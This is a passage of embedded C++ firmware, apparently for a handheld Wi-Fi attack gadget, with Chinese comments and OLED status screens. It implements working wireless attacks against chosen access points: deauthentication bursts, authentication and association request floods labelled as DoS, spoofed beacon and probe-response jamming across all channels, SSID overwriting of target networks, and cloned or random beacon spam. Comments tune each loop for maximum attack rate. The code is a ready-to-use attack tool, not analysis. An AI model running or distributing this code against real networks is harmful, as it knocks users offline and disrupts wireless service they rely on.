          sendFixedReasonDeauthBurst(scan_results[selectedIndex].bssid, 1, 1, g_deauthState.packetCount, 5);
          sendFixedReasonDeauthBurst(scan_results[selectedIndex].bssid, 4, 1, g_deauthState.packetCount, 5);
          sendFixedReasonDeauthBurst(scan_results[selectedIndex].bssid, 16, 1, g_deauthState.packetCount, 5);
        }
        
        // LED反馈
        if (g_deauthState.packetCount >= 100) {
          digitalWrite(LED_R, HIGH);
          delay(10);
          digitalWrite(LED_R, LOW);
          g_deauthState.packetCount = 0;
        }
        break; // 每次只处理一个目标
      }
    }
  }
}

// 兼容包装器：保持原函数签名
void AutoMulti() {
  startAutoMultiAttack();
  // 等待攻击完成或用户停止
  while (g_deauthState.running) {
    processAutoMultiAttack();
  }
}
// 兼容包装器：保持原函数签名
void All() {
  startAllAttack();
  // 等待攻击完成或用户停止
  while (g_deauthState.running) {
    processAllAttack();
  }
}


// 兼容包装器：保持原函数签名
void BeaconDeauth() {
  startBeaconDeauthAttack();
  // 等待攻击完成或用户停止
  while (g_deauthState.running) {
    processBeaconDeauthAttack();
  }
}
void generateRandomMAC(uint8_t* mac) {
  for (int i = 0; i < 6; i++) {
    mac[i] = random(0, 256);
  }
  // 确保MAC地址符合规范
  mac[0] &= 0xFC; // 清除最低两位
  mac[0] |= 0x02; // 设置为随机静态地址
}

// ===== 信标攻击通用辅助函数 =====
// 生成随机SSID后缀
String generateRandomSuffix() {
  String suffix = "";
  suffix += char('a' + (random(0,26)));
  suffix += char('a' + (random(0,26)));
  return suffix;
}

// 创建带随机后缀的假SSID
String createFakeSSID(const String& originalSSID) {
  return originalSSID + String("(") + generateRandomSuffix() + String(")");
}

// 在指定信道上发送信标帧
void sendBeaconOnChannel(int channel, const char* ssid, int cloneCount, int sendCount, int delayMs = 0) {
  wext_set_channel(WLAN0_NAME, channel);
  for (int c = 0; c < cloneCount; c++) {
    uint8_t tempMac[6];
    generateRandomMAC(tempMac);
    String fakeSsid = createFakeSSID(String(ssid));
    const char *fakeSsidCstr = fakeSsid.c_str();
    
    for (int x = 0; x < sendCount; x++) {
      wifi_tx_beacon_frame(tempMac, (void *)BROADCAST_MAC, fakeSsidCstr);
      if (delayMs > 0) delay(delayMs);
    }
    if (delayMs > 0) delay(delayMs * 2); // 克隆之间的延时
  }
}

// ===== 连接干扰：跨信道伪造同名信标与探测响应 =====

// 复用函数：绘制连接干扰攻击状态页面
void drawLinkJammerStatusPage(const String& ssid, bool clearDisplay = true) {
  if (clearDisplay) {
    display.clearDisplay();
  }
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  
  // 标题行
  oledDrawCenteredLine("[多信道干扰中]", 18);
  
  // SSID行
  oledDrawCenteredLine(ssid.c_str(), 32);
  
  // 底部提示行
  const char* bottomHint = "尽可能靠近目标客户端";
  int hintWidth = u8g2_for_adafruit_gfx.getUTF8Width(bottomHint);
  int hintX = (display.width() - hintWidth) / 2;
  u8g2_for_adafruit_gfx.setCursor(hintX, 46);
  u8g2_for_adafruit_gfx.print(bottomHint);
  
  if (clearDisplay) {
    display.display();
  }
}

// 复用函数：绘制信标广播篡改状态页面
void drawBeaconTamperStatusPage(const String& status, bool clearDisplay = true) {
  if (clearDisplay) {
    display.clearDisplay();
  }
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  
  // 标题行
  oledDrawCenteredLine("[广播黑洞运行中]", 18);
  
  // 状态行
  oledDrawCenteredLine(status.c_str(), 32);
  
  // 底部提示行
  const char* bottomHint = "吞噬目标AP信标数据";
  int hintWidth = u8g2_for_adafruit_gfx.getUTF8Width(bottomHint);
  int hintX = (display.width() - hintWidth) / 2;
  u8g2_for_adafruit_gfx.setCursor(hintX, 46);
  u8g2_for_adafruit_gfx.print(bottomHint);
  
  if (clearDisplay) {
    display.display();
  }
}

// ===== 请求发送：高效认证/关联请求泛洪 =====
void drawRequestFloodStatus(const String& ssid, bool clearDisplay = true) {
  if (clearDisplay) {
    display.clearDisplay();
  }
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  oledDrawCenteredLine("[Dos攻击帧发送中]", 18);
  oledDrawCenteredLine(ssid.c_str(), 32);
  if (clearDisplay) display.display();
}

void RequestFlood() {
  if (SelectedVector.empty()) {
    showModalMessage("未找到有效SSID");
    return;
  }

  // 多选目标时显示第一个目标的SSID，但攻击所有选中的目标
  String displaySSID = scan_results[SelectedVector[0]].ssid;
  if (SelectedVector.size() > 1) {
    displaySSID = "多目标攻击中";
  }

  drawRequestFloodStatus(displaySSID);
  startAttackLED();

  // 预构建所有目标的信息
  struct TargetInfo {
    String ssid;
    const uint8_t* bssid;
    int channel;
  };
  
  std::vector<TargetInfo> targets;
  targets.reserve(SelectedVector.size());
  
  for (int selectedIndex : SelectedVector) {
    if (selectedIndex >= 0 && selectedIndex < (int)scan_results.size()) {
      TargetInfo target;
      target.ssid = scan_results[selectedIndex].ssid;
      target.bssid = scan_results[selectedIndex].bssid;
      target.channel = scan_results[selectedIndex].channel;
      targets.push_back(target);
    }
  }

  uint8_t staMac[6];
  AuthReqFrame arf; size_t arflen;
  AssocReqFrame asf; size_t asflen;

  while (true) {
    if ((digitalRead(KEY_OK_PIN()) == LOW) || (digitalRead(KEY_BACK_PIN()) == LOW)) {
      digitalWrite(LED_R, LOW); digitalWrite(LED_G, LOW); digitalWrite(LED_B, LOW);
      delay(200);
      stabilizeButtonState();
      if (showConfirmModal("停止Dos攻击")) {
        break;
      } else {
        startAttackLED();
        drawRequestFloodStatus(displaySSID);
      }
    }

    // 对每个目标进行攻击
    for (const auto& target : targets) {
      wext_set_channel(WLAN0_NAME, target.channel);

      // 更换随机STA MAC，构建并突发发送
      generateRandomMAC(staMac);
      arflen = wifi_build_auth_req(staMac, (void*)target.bssid, arf);
      asflen = wifi_build_assoc_req(staMac, (void*)target.bssid, target.ssid.c_str(), asf);

      // 突发：大幅增加发包数量，提高攻击强度
      for (int i = 0; i < 20; i++) { wifi_tx_raw_frame(&arf, arflen); }
      for (int i = 0; i < 25; i++) { wifi_tx_raw_frame(&asf, asflen); }
      
      // 移除目标间延时，提高攻击效率
    }
  }
}

void LinkJammer() {
  if (SelectedVector.empty()) {
    showModalMessage("未找到有效SSID");
    return;
  }

  // 多选目标时显示第一个目标的SSID，但攻击所有选中的目标
  String displaySSID = scan_results[SelectedVector[0]].ssid;
  if (SelectedVector.size() > 1) {
    displaySSID = "多目标攻击中";
  }

  // 使用复用函数绘制初始状态页面
  drawLinkJammerStatusPage(displaySSID);
  
  // LED提示
  startAttackLED();

  // 预构建所有目标的帧缓冲
  struct TargetFrame {
    String ssid;
    const uint8_t* bssid;
    int channel;
    BeaconFrame bf;
    size_t blen;
    ProbeRespFrame prf;
    size_t prlen;
  };
  
  std::vector<TargetFrame> targets;
  targets.reserve(SelectedVector.size());
  
  for (int selectedIndex : SelectedVector) {
    if (selectedIndex >= 0 && selectedIndex < (int)scan_results.size()) {
      TargetFrame target;
      target.ssid = scan_results[selectedIndex].ssid;
      target.bssid = scan_results[selectedIndex].bssid;
      target.channel = scan_results[selectedIndex].channel;
      
      // 预构建帧缓冲
      uint8_t tempMac[6];
      memcpy(tempMac, target.bssid, 6);
      target.blen = wifi_build_beacon_frame(tempMac, (void*)BROADCAST_MAC, target.ssid.c_str(), target.bf);
      target.prlen = wifi_build_probe_resp_frame(tempMac, (void*)BROADCAST_MAC, target.ssid.c_str(), target.prf);
      
      targets.push_back(target);
    }
  }

  // 目标信道列表：全表
  std::vector<int> channels;
  channels.reserve(sizeof(allChannels)/sizeof(allChannels[0]));
  for (int ch : allChannels) channels.push_back(ch);



  while (true) {
    // 停止条件：OK/BACK 任意键 -> 确认
    if ((digitalRead(KEY_OK_PIN()) == LOW) || (digitalRead(KEY_BACK_PIN()) == LOW)) {
      digitalWrite(LED_R, LOW); digitalWrite(LED_G, LOW); digitalWrite(LED_B, LOW);
      delay(200);
      // 稳定按键状态，为确认弹窗做准备
      stabilizeButtonState();
      if (showConfirmModal("停止连接干扰")) {
        break;
      } else {
        // 取消则继续攻击，重新启动LED和显示
        startAttackLED();
        drawLinkJammerStatusPage(displaySSID);
      }
    }

    for (int ch : channels) {
      // 在每个信道处理前检查按键状态
      if ((digitalRead(KEY_OK_PIN()) == LOW) || (digitalRead(KEY_BACK_PIN()) == LOW)) {
        digitalWrite(LED_R, LOW); digitalWrite(LED_G, LOW); digitalWrite(LED_B, LOW);
        delay(200);
        // 稳定按键状态，为确认弹窗做准备
        stabilizeButtonState();
        if (showConfirmModal("停止连接干扰")) {
          return; // 直接返回，退出整个函数
        } else {
          // 取消则继续攻击，重新启动LED和显示
          startAttackLED();
          drawLinkJammerStatusPage(displaySSID);
        }
      }
      
      wext_set_channel(WLAN0_NAME, ch);
      
      // 对每个目标发送帧，按信道分组优化效率
      for (const auto& target : targets) {
        // 大幅提高突发发送速率，最大化攻击效果
        for (int i = 0; i < 25; i++) {
          wifi_tx_raw_frame((void*)&target.bf, target.blen);
        }
        for (int i = 0; i < 30; i++) {
          wifi_tx_raw_frame((void*)&target.prf, target.prlen);
        }
        // 移除目标间延时，提高攻击效率
      }
      // 移除信道间延时，实现最高攻击速率
    }
  }
}

void BeaconTamper() {
  if (SelectedVector.empty()) {
    if (showSelectSSIDConfirmModal()) {
      drawssid(); // 进入AP/SSID选择页面
    }
    return;
  }

  // 多选目标时显示第一个目标的SSID，但攻击所有选中的目标
  String displaySSID = scan_results[SelectedVector[0]].ssid;
  if (SelectedVector.size() > 1) {
    displaySSID = "多目标吞噬中";
  }

  // 使用复用函数绘制初始状态页面
  drawBeaconTamperStatusPage(displaySSID);
  
  // LED提示
  startAttackLED();

  // 预构建所有目标的帧缓冲
  struct TargetFrame {
    String ssid;
    const uint8_t* bssid;
    int channel;
    BeaconFrame bf;
    size_t blen;
    ProbeRespFrame prf;
    size_t prlen;
  };
  
  std::vector<TargetFrame> targets;
  targets.reserve(SelectedVector.size());
  
  // 处理选中的AP
  for (int selectedIndex : SelectedVector) {
    if (selectedIndex >= 0 && selectedIndex < (int)scan_results.size()) {
      TargetFrame target;
      target.ssid = "[已吞噬喵~]";  // 完全替换SSID
      target.bssid = scan_results[selectedIndex].bssid;
      target.channel = scan_results[selectedIndex].channel;
      
      // 预构建帧缓冲
      uint8_t tempMac[6];
      memcpy(tempMac, target.bssid, 6);
      target.blen = wifi_build_beacon_frame(tempMac, (void*)BROADCAST_MAC, target.ssid.c_str(), target.bf);
      target.prlen = wifi_build_probe_resp_frame(tempMac, (void*)BROADCAST_MAC, target.ssid.c_str(), target.prf);
      
      targets.push_back(target);
    }
  }

  // 目标信道列表：全表
  std::vector<int> channels;
  channels.reserve(sizeof(allChannels)/sizeof(allChannels[0]));
  for (int ch : allChannels) channels.push_back(ch);

  while (true) {
    // 停止条件：OK/BACK 任意键 -> 确认
    if ((digitalRead(KEY_OK_PIN()) == LOW) || (digitalRead(KEY_BACK_PIN()) == LOW)) {
      digitalWrite(LED_R, LOW); digitalWrite(LED_G, LOW); digitalWrite(LED_B, LOW);
      delay(200);
      // 稳定按键状态，为确认弹窗做准备
      stabilizeButtonState();
      if (showConfirmModal("停止广播黑洞")) {
        break;
      } else {
        // 取消则继续攻击，重新启动LED和显示
        startAttackLED();
        drawBeaconTamperStatusPage(displaySSID);
      }
    }

    for (int ch : channels) {
      // 在每个信道处理前检查按键状态
      if ((digitalRead(KEY_OK_PIN()) == LOW) || (digitalRead(KEY_BACK_PIN()) == LOW)) {
        digitalWrite(LED_R, LOW); digitalWrite(LED_G, LOW); digitalWrite(LED_B, LOW);
        delay(200);
        // 稳定按键状态，为确认弹窗做准备
        stabilizeButtonState();
        if (showConfirmModal("停止广播黑洞")) {
          return; // 直接返回，退出整个函数
        } else {
          // 取消则继续攻击，重新启动LED和显示
          startAttackLED();
          drawBeaconTamperStatusPage(displaySSID);
        }
      }
      
      wext_set_channel(WLAN0_NAME, ch);
      
      // 对每个目标发送帧，按信道分组优化效率
      for (const auto& target : targets) {
        // 大幅提高突发发送速率，最大化攻击效果
        for (int i = 0; i < 25; i++) {
          wifi_tx_raw_frame((void*)&target.bf, target.blen);
        }
        for (int i = 0; i < 30; i++) {
          wifi_tx_raw_frame((void*)&target.prf, target.prlen);
        }
        // 移除目标间延时，提高攻击效率
      }
      // 移除信道间延时，实现最高攻击速率
    }
  }
}

// 在指定信道上发送信标帧（Web UI版本，使用BeaconFrame）
void sendBeaconOnChannelWeb(int channel, const char* ssid, int cloneCount, int sendCount, int delayMs = 0) {
  wext_set_channel(WLAN0_NAME, channel);
  for (int c = 0; c < cloneCount; c++) {
    uint8_t tempMac[6];
    generateRandomMAC(tempMac);
    // WebUI路径：与"暴力克隆"一致，为名称添加随机后缀；同时保证总长度<=32字节
    // 后缀形如 "(ab)"，固定4字节（ASCII）。
    int maxBaseBytes = 32 - 4; if (maxBaseBytes < 0) maxBaseBytes = 0;
    String base = utf8TruncateByBytes(String(ssid), maxBaseBytes);
    String fakeSsid = createFakeSSID(base);
    const char *fakeSsidCstr = fakeSsid.c_str();
    
    BeaconFrame bf; 
    size_t blen = wifi_build_beacon_frame(tempMac, (void *)BROADCAST_MAC, fakeSsidCstr, bf);
    
    for (int x = 0; x < sendCount; x++) {
      wifi_tx_raw_frame(&bf, blen);
      if (delayMs > 0) delay(delayMs);
    }
    if (delayMs > 0) delay(delayMs * 2); // 克隆之间的延时
  }
}

// 执行跨频段信标攻击的核心逻辑
void executeCrossBandBeaconAttack(const String& ssid, int originalChannel, bool isStableMode = false) {
  // 攻击参数配置
  struct AttackConfig {
    int originalCloneCount;
    int originalSendCount;
    int crossCloneCount;
    int crossSendCount;
    int delayMs;
  };
  
  AttackConfig config;
  if (isStableMode) {
    // 稳定模式
    config = {5, 3, 4, 2, 2};
  } else {
    // 暴力模式
    config = {10, 5, 8, 4, 0};
  }
  
  if (is24GChannel(originalChannel)) {
    // 2.4G频段SSID：在原始信道和5G频段常用信道上都发送信标
    
    // 原始2.4G信道
    if ((beaconBandMode == 0) || (beaconBandMode == 2)) {
      sendBeaconOnChannel(originalChannel, ssid.c_str(), 
                         config.originalCloneCount, config.originalSendCount, config.delayMs);
    }
    
    // 5G频段同名信标帧（在常用5G信道上）
    if ((beaconBandMode == 0) || (beaconBandMode == 1)) {
      int fiveGChannels[] = {36, 40, 44, 48, 52, 56, 60, 64, 100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144, 149, 153, 157, 161, 165};
      for (int fiveGCh : fiveGChannels) {
        sendBeaconOnChannel(fiveGCh, ssid.c_str(), 
                           config.crossCloneCount, config.crossSendCount, config.delayMs);
        if (isStableMode) delay(5); // 减少信道间延时，提高攻击效率
      }
    }
  } else if (is5GChannel(originalChannel)) {
    // 5G频段SSID：在原始信道和2.4G频段常用信道上都发送信标
    
    // 原始5G信道
    if ((beaconBandMode == 0) || (beaconBandMode == 1)) {
      sendBeaconOnChannel(originalChannel, ssid.c_str(), 
                         config.originalCloneCount, config.originalSendCount, config.delayMs);
    }
    
    // 2.4G频段同名信标帧（在常用2.4G信道上）
    if ((beaconBandMode == 0) || (beaconBandMode == 2)) {
      int two4GChannels[] = {1, 6, 11}; // 常用2.4G信道
      for (int two4GCh : two4GChannels) {
        sendBeaconOnChannel(two4GCh, ssid.c_str(), 
                           config.crossCloneCount, config.crossSendCount, config.delayMs);
        if (isStableMode) delay(5); // 减少信道间延时，提高攻击效率
      }
    }
  }
}
// 执行跨频段信标攻击的核心逻辑（Web UI版本）
void executeCrossBandBeaconAttackWeb(const String& ssid, int originalChannel, bool isStableMode = false) {
  // 攻击参数配置
  struct AttackConfig {
    int originalCloneCount;
    int originalSendCount;
    int crossCloneCount;
    int crossSendCount;
    int delayMs;
  };
  
  AttackConfig config;
  if (isStableMode) {
    // 稳定模式
    config = {10, 3, 4, 2, 2};
  } else {
    // 暴力模式
    config = {10, 5, 8, 4, 0};
  }
  
  if (is24GChannel(originalChannel)) {
    // 2.4G频段SSID：在原始信道和5G频段常用信道上都发送信标
    
    // 原始2.4G信道
    if ((beaconBandMode == 0) || (beaconBandMode == 2)) {
      sendBeaconOnChannelWeb(originalChannel, ssid.c_str(), 
                             config.originalCloneCount, config.originalSendCount, config.delayMs);
    }
    
    // 5G频段同名信标帧（在常用5G信道上）
    if ((beaconBandMode == 0) || (beaconBandMode == 1)) {
      int fiveGChannels[] = {36, 40, 44, 48, 52, 56, 60, 64, 100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144, 149, 153, 157, 161, 165};
      for (int fiveGCh : fiveGChannels) {
        sendBeaconOnChannelWeb(fiveGCh, ssid.c_str(), 
                               config.crossCloneCount, config.crossSendCount, config.delayMs);
        if (isStableMode) delay(3); // 进一步减少信道间延时，最大化攻击效率
      }
    }
  } else if (is5GChannel(originalChannel)) {
    // 5G频段SSID：在原始信道和2.4G频段常用信道上都发送信标
    
    // 原始5G信道
    if ((beaconBandMode == 0) || (beaconBandMode == 1)) {
      sendBeaconOnChannelWeb(originalChannel, ssid.c_str(), 
                             config.originalCloneCount, config.originalSendCount, config.delayMs);
    }
    
    // 2.4G频段同名信标帧（在常用2.4G信道上）
    if ((beaconBandMode == 0) || (beaconBandMode == 2)) {
      int two4GChannels[] = {1, 6, 11}; // 常用2.4G信道
      for (int two4GCh : two4GChannels) {
        sendBeaconOnChannelWeb(two4GCh, ssid.c_str(), 
                               config.crossCloneCount, config.crossSendCount, config.delayMs);
        if (isStableMode) delay(3); // 进一步减少信道间延时，最大化攻击效率
      }
    }
  }
}
void Beacon() {
  Serial.println("=== 启动克隆已选AP(暴力) ===");
  Serial.println("攻击模式: 克隆已选AP(暴力)");
  Serial.println("攻击强度: 10");
  
  display.clearDisplay();
  display.setTextColor(SSD1306_WHITE);
  display.setTextSize(1);
  
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  oledDrawCenteredLine("正在克隆信标帧", 25);
  
  // LED控制：红灯闪烁
  startAttackLED();

  unsigned long prevBlink = 0;
  bool redState = true;
  const int blinkInterval = 800;

  // OLED行区域：显示生成的SSID，单目标0.5s，多目标1s
  const int ssidLineY = 42;
  static unsigned long lastSSIDDrawMs = 0;
  bool singleTargetDrawn = false;

  while (true) {
    unsigned long now = millis();
    
    if (now - prevBlink >= blinkInterval) {
      redState = !redState;
      digitalWrite(LED_R, redState ? HIGH : LOW);
      prevBlink = now;
    }
    
    if ((digitalRead(KEY_OK_PIN()) == LOW) || (digitalRead(KEY_BACK_PIN()) == LOW)){
      digitalWrite(LED_R, LOW);
      digitalWrite(LED_G, LOW);
      digitalWrite(LED_B, LOW);
      delay(200);
      // 显示确认弹窗
      if (showConfirmModal("确认停止攻击")) {
        BeaconMenu();
        break;
      }
      // 取消则继续攻击，重新启动LED
      startAttackLED();
      // 重新绘制攻击状态页面，避免确认弹窗残留
      display.clearDisplay();
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      oledDrawCenteredLine("正在克隆信标帧", 25);
    }

    if (!SelectedVector.empty()) {
      // 单目标：仅绘制一次；多目标：1s刷新
      unsigned long intervalMs = (SelectedVector.size() > 1) ? 1000UL : 0UL;
      for (int selectedIndex : SelectedVector) {
        if (selectedIndex >= 0 && selectedIndex < (int)scan_results.size()) {
          String ssid1 = scan_results[selectedIndex].ssid;
          int ch = scan_results[selectedIndex].channel;
          
          // 使用通用跨频段信标攻击函数（暴力模式）
          executeCrossBandBeaconAttack(ssid1, ch, false);

          // 单目标仅绘制一次；多目标定时刷新
          if (SelectedVector.size() == 1) {
            if (!singleTargetDrawn) {
              String fakeName = createFakeSSID(ssid1);
              oledDrawCenteredLine(fakeName.c_str(), ssidLineY);
              singleTargetDrawn = true;
            }
          } else {
            String fakeName = createFakeSSID(ssid1);
            oledMaybeDrawCenteredLine(fakeName.c_str(), ssidLineY, lastSSIDDrawMs, intervalMs);
          }
        }
      }
    } else {
      // 如果没有选择特定SSID，攻击所有扫描到的网络（视为多目标，1s刷新）
      const unsigned long intervalMs = 1000UL;
      for (size_t i = 0; i < scan_results.size(); i++) {
        String ssid1 = scan_results[i].ssid;
        int ch = scan_results[i].channel;
        
        // 使用通用跨频段信标攻击函数（暴力模式）
        executeCrossBandBeaconAttack(ssid1, ch, false);

        String fakeName = createFakeSSID(ssid1);
        oledMaybeDrawCenteredLine(fakeName.c_str(), ssidLineY, lastSSIDDrawMs, intervalMs);
      }
    }
  }
}

void StableBeacon() {
  Serial.println("=== 启动克隆已选AP(稳定) ===");
  Serial.println("攻击模式: 克隆已选AP(稳定)");
  Serial.println("攻击强度: 5 (稳定模式)");
  
  display.clearDisplay();
  display.setTextColor(SSD1306_WHITE);
  display.setTextSize(1);
  
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  oledDrawCenteredLine("正在克隆信标帧", 25);
  
  // LED控制：红灯闪烁
  startAttackLED();

  unsigned long prevBlink = 0;
  bool redState = true;
  const int blinkInterval = 800;

  // OLED行区域：显示生成的SSID，单目标0.5s，多目标1s
  const int ssidLineY = 42;
  static unsigned long lastSSIDDrawMs = 0;
  bool singleTargetDrawn = false;

  while (true) {
    unsigned long now = millis();
    
    if (now - prevBlink >= blinkInterval) {
      redState = !redState;
      digitalWrite(LED_R, redState ? HIGH : LOW);
      prevBlink = now;
    }
    
    if ((digitalRead(KEY_OK_PIN()) == LOW) || (digitalRead(KEY_BACK_PIN()) == LOW)){
      digitalWrite(LED_R, LOW);
      digitalWrite(LED_G, LOW);
      digitalWrite(LED_B, LOW);
      delay(200);
      // 显示确认弹窗
      if (showConfirmModal("确认停止攻击")) {
        BeaconMenu();
        break;
      }
      // 取消则继续攻击，重新启动LED
      startAttackLED();
      // 重新绘制攻击状态页面，避免确认弹窗残留
      display.clearDisplay();
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      oledDrawCenteredLine("正在克隆信标帧", 25);
    }

    if (!SelectedVector.empty()) {
      unsigned long intervalMs = (SelectedVector.size() > 1) ? 1000UL : 0UL;
      for (int selectedIndex : SelectedVector) {
        if (selectedIndex >= 0 && selectedIndex < (int)scan_results.size()) {
          String ssid1 = scan_results[selectedIndex].ssid;
          int ch = scan_results[selectedIndex].channel;
          
          // 使用通用跨频段信标攻击函数（稳定模式）
          executeCrossBandBeaconAttack(ssid1, ch, true);

          // 单目标仅绘制一次；多目标定时刷新
          if (SelectedVector.size() == 1) {
            if (!singleTargetDrawn) {
              String fakeName = createFakeSSID(ssid1);
              oledDrawCenteredLine(fakeName.c_str(), ssidLineY);
              singleTargetDrawn = true;
            }
          } else {
            String fakeName = createFakeSSID(ssid1);
            oledMaybeDrawCenteredLine(fakeName.c_str(), ssidLineY, lastSSIDDrawMs, intervalMs);
          }
        }
      }
    } else {
      // 如果没有选择特定SSID，攻击所有扫描到的网络（视为多目标，1s刷新）
      const unsigned long intervalMs = 1000UL;
      for (size_t i = 0; i < scan_results.size(); i++) {
        String ssid1 = scan_results[i].ssid;
        int ch = scan_results[i].channel;
        
        // 使用通用跨频段信标攻击函数（稳定模式）
        executeCrossBandBeaconAttack(ssid1, ch, true);

        String fakeName = createFakeSSID(ssid1);
        oledMaybeDrawCenteredLine(fakeName.c_str(), ssidLineY, lastSSIDDrawMs, intervalMs);
      }
    }
  }
}
// OLED 频段选择菜单：综合 / 5G / 2.4G
// 返回 true 表示确认并已写入 beaconBandMode；返回 false 表示取消（BACK）
bool BeaconBandMenu() {
  int state = beaconBandMode; // 初始光标基于当前模式
  
  while (true) {
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      delay(200);
      return false;
    }
    if (digitalRead(KEY_OK_PIN()) == LOW) {
      delay(200);
      beaconBandMode = state;
      return true;
    }
    if (digitalRead(KEY_UP_PIN()) == LOW) {
      delay(200);
      if (state > 0) state--;
    }
    if (digitalRead(KEY_DOWN_PIN()) == LOW) {
      delay(200);
      if (state < 2) state++;
    }

    display.clearDisplay();
    display.setTextSize(1);
    
    // 显示标题
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(32, 12);
    u8g2_for_adafruit_gfx.print("[选择发包频段]");
    
    // 选项顺序：综合，5G，2.4G
    const char* items[] = {"混合(2.4G+5G)", "5G 频段", "2.4G 频段"};
    for (int i = 0; i < 3; i++) {
      int yPos = 20 + i * 16; // 从第20行开始，为标题留出空间
      if (i == state) {
        display.fillRoundRect(0, yPos-2, display.width(), 14, 2, SSD1306_WHITE);
        u8g2_for_adafruit_gfx.setFontMode(1);
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_BLACK);
        u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
        u8g2_for_adafruit_gfx.print(items[i]);
        drawRightChevron(yPos-2, 14, true);
      } else {
        u8g2_for_adafruit_gfx.setFontMode(1);
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
        u8g2_for_adafruit_gfx.setCursor(5, yPos+10);
        u8g2_for_adafruit_gfx.print(items[i]);
        drawRightChevron(yPos-2, 14, false);
      }
    }
    display.display();
    delay(50);
  }
}
String generateRandomString(int len){
  String randstr = "";
  const char setchar[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";

  for (int i = 0; i < len; i++){
    int index = random(0,strlen(setchar));
    randstr += setchar[index];

  }
  return randstr;
}
char randomString[19];
void RandomBeacon() {
  Serial.println("=== 启动随机信标攻击 ===");
  Serial.println("攻击模式: 随机信标攻击");
  Serial.println("攻击强度: 10");
  
  display.clearDisplay();
  display.setTextColor(SSD1306_WHITE);
  display.setTextSize(1);
  
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  oledDrawCenteredLine("随机信标攻击中", 25);
  
  // LED控制：红灯闪烁
  startAttackLED();

  unsigned long prevBlink = 0;
  bool redState = true;
  const int blinkInterval = 800;

  // OLED行区域：在"攻击中..."下一行显示SSID（尽量少刷新）
  const int ssidLineY = 42; // 行基线
  static unsigned long lastSSIDDrawMs = 0;
  const unsigned long randomSSIDIntervalMs = 500; // 0.5s 刷新

  std::vector<int> targetChannels;
  
  if (!SelectedVector.empty()) {
    for (int selectedIndex : SelectedVector) {
      if (selectedIndex >= 0 && selectedIndex < (int)scan_results.size()) {
        int channel = scan_results[selectedIndex].channel;
        bool channelExists = false;
        for (int existingChannel : targetChannels) {
          if (existingChannel == channel) {
            channelExists = true;
            break;
          }
        }
        if (!channelExists) {
          // 根据频段选择过滤
          bool include = (beaconBandMode == 0) || (beaconBandMode == 2 && is24GChannel(channel)) || (beaconBandMode == 1 && is5GChannel(channel));
          if (include) targetChannels.push_back(channel);
        }
      }
    }
  } else {
    for (int channel : allChannels) {
      bool include = (beaconBandMode == 0) || (beaconBandMode == 2 && is24GChannel(channel)) || (beaconBandMode == 1 && is5GChannel(channel));
      if (include) targetChannels.push_back(channel);
    }
  }

  while (true) {
    unsigned long now = millis();
    
    if (now - prevBlink >= blinkInterval) {
      redState = !redState;
      digitalWrite(LED_R, redState ? HIGH : LOW);
      prevBlink = now;
    }
    
    if ((digitalRead(KEY_OK_PIN()) == LOW) || (digitalRead(KEY_BACK_PIN()) == LOW)){
      digitalWrite(LED_R, LOW);
      digitalWrite(LED_G, LOW);
      digitalWrite(LED_B, LOW);
      delay(200);
      // 显示确认弹窗
      if (showConfirmModal("确认停止攻击")) {
        BeaconMenu();
        break;
      }
      // 取消则继续攻击，重新启动LED
      startAttackLED();
      // 重新绘制攻击状态页面，避免确认弹窗残留
      display.clearDisplay();
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      oledDrawCenteredLine("随机信标攻击中", 25);
    }

    int randomIndex = random(0, targetChannels.size());
    int randomChannel = targetChannels[randomIndex];
    
    String ssid2 = generateRandomString(10);
    
    for (int i = 0; i < 6; i++) {
      byte randomByte = random(0x00, 0xFF);
      snprintf(randomString + i * 3, 4, "\\x%02X", randomByte);
    }
    
    const char * ssid_cstr2 = ssid2.c_str();
    wext_set_channel(WLAN0_NAME, randomChannel);
    
    for (int x = 0; x < attackPowerBeaconBurst(); x++) {
      wifi_tx_beacon_frame(randomString, (void *)BROADCAST_MAC, ssid_cstr2);
    }

    // 综合模式：交替另一个频段的一个快速信标，提升感知覆盖
    if (beaconBandMode == 0) {
      // 简单策略：从另一个频段挑一个固定常用信道
      int altCh = is24GChannel(randomChannel) ? 36 : 6;
      wext_set_channel(WLAN0_NAME, altCh);
      for (int x = 0; x < attackPowerBeaconBurst() / 2 + 1; x++) {
        wifi_tx_beacon_frame(randomString, (void *)BROADCAST_MAC, ssid_cstr2);
      }
    }

    // 刷新OLED中部SSID显示（每0.5秒一次，居中显示）
    oledMaybeDrawCenteredLine(ssid_cstr2, ssidLineY, lastSSIDDrawMs, randomSSIDIntervalMs);
  }
}
int becaonstate = 0;

void BeaconMenu(){
  becaonstate = 0;
  
  // 去抖，与首页/攻击页一致
  unsigned long lastUpTime = 0;
  unsigned long lastDownTime = 0;
  unsigned long lastBackTime = 0;
  unsigned long lastOkTime = 0;
  
  while (true) {
    unsigned long currentTime = millis();
    if(digitalRead(KEY_BACK_PIN())==LOW) {
